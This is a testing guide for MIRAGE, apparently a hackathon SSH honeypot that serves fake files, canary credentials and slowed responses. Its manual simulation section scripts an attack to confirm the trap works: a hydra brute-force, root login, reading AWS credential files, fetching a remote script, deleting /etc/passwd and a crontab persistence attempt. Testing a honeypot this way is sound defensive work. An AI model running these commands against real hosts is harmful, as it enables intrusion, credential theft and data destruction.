# TESTING.md — Testing Strategy

# Author: 4f4d

## Overview

MIRAGE has three test layers: unit tests (pytest), integration tests
(FastAPI TestClient), and a full smoke test (bash). Run them in that order.

---

## Layer 1 — Unit tests

```bash
# Install test dependencies (run once)
pip install pytest pytest-asyncio --break-system-packages

# Run all unit tests
cd ~/mirage
make test

# Run specific suites
python -m pytest tests/test_dormammu.py  -v   # shell + VFS + time dilation
python -m pytest tests/test_canary.py   -v   # token generation + store
python -m pytest tests/test_ai_engine.py -v  # classifier + profiler + reports
python -m pytest tests/test_backend.py  -v   # FastAPI API endpoints
```

All unit tests must pass with no network access (Ollama calls are mocked).

---

## Layer 2 — Integration smoke test

Requires all Docker containers to be running (`make up`).

```bash
bash tests/smoke_test.sh localhost
```

Checks: containers up, ports open, API responding, event pipeline working,
Cowrie log files present, Ollama reachable.

Expected output: all checks green. If any fail, the output tells you exactly
which check failed and what to investigate.

---

## Layer 3 — Manual attack simulation

Tests the full Dormammu Protocol end-to-end with a real SSH session.

**Requirements:** a second machine or terminal on the same network. Install
`hydra` and `ssh` (standard on most Linux distros).

```bash
# Step 1: Brute-force (from attacker machine)
hydra -l root -P tests/wordlist.txt ssh://TARGET_IP -t 4 -V

# Step 2: Shell session (use a password from wordlist.txt)
ssh root@TARGET_IP

# Step 3: Run these commands and verify each response
whoami                        # → root
id                            # → uid=0(root) gid=0(root)
ls /root                      # → .aws .bash_history .ssh backup.tar.gz
cat /root/.aws/credentials    # → fake AWS key with canary token embedded
wget http://example.com/x.sh  # → fake download progress, slow (time dilation)
chmod +x x.sh                 # → empty (silent success)
rm /etc/passwd                # → empty (silent — file still exists after)
cat /etc/passwd               # → file still present (rm is a no-op)
crontab -e                    # → empty (persistence attempt logged)

# Step 4: Verify dashboard shows all events in real time
#         open http://TARGET_IP:3000

# Step 5: Generate incident report
curl http://TARGET_IP:8000/report/SESSION_ID | python3 -m json.tool
```

Verify: time between command responses increases as cmd_count grows.
Verify: Telegram alert fires on login.success (if configured).
Verify: all commands appear in dashboard event feed with correct severity.

---

## Layer 4 — Synthetic event injection

Tests the backend pipeline without needing an actual attacker.
Used during development when Docker is up but no attack traffic exists.

```bash
make simulate
```

This sends 9 synthetic events (failed logins, success, commands) to the
backend and prints each response code. Check the dashboard to confirm they
appear live.

---

## Common failure modes and fixes

| Symptom | Likely cause | Fix |
|---|---|---|
| `test_dormammu` fails on VFS tests | `virtual_fs.py` methods not implemented | Implement `ls()`, `cat()`, `drop_canary()` in VirtualFS |
| `test_canary` store tests fail with `NotImplementedError` | token_store.py still has stubs | File should be fully implemented — check for stub residue |
| `test_backend` 422 on POST /event | Pydantic model mismatch | Check `backend/models.py` field names match what test sends |
| Smoke test: port 22 closed | Cowrie container not started | `docker compose logs cowrie` — check for config errors |
| Smoke test: backend unreachable | Backend container crashed | `docker compose logs backend` — usually an import error |
| Dashboard blank | WebSocket URL wrong | Check `VITE_BACKEND_URL` env var matches your server IP |
| Ollama check fails | Model not pulled | `ollama pull qwen3.5:2b` on the host |
| Time dilation test flaky | Jitter makes timing non-deterministic | Tests use `jitter=0.0` in DilationConfig — verify this |

---

## What the AI tests mock

`tests/test_ai_engine.py` mocks `ai_engine.profiler.profile_session` using
`unittest.mock.AsyncMock`. This means:

- Tests run entirely offline — no Ollama needed
- Tests verify the report structure and fallback logic, not the LLM output
- To test real LLM output: run `ollama pull qwen3.5:2b` then call
  `profiler.profile_session(commands)` directly from a Python REPL

---

## Coverage targets

For the hackathon, aim for the following before the demo:

- `protocols/dormammu/` — 100% (all shell commands tested)
- `protocols/canary/` — 100% (token gen + store)
- `ai_engine/classifier.py` — 100% (every tool signature tested)
- `backend/main.py` — all endpoints tested
- `ai_engine/profiler.py` — mocked, fallback path tested
- Stubs (`mirage_svc`, `hydra`) — at minimum, no import errors
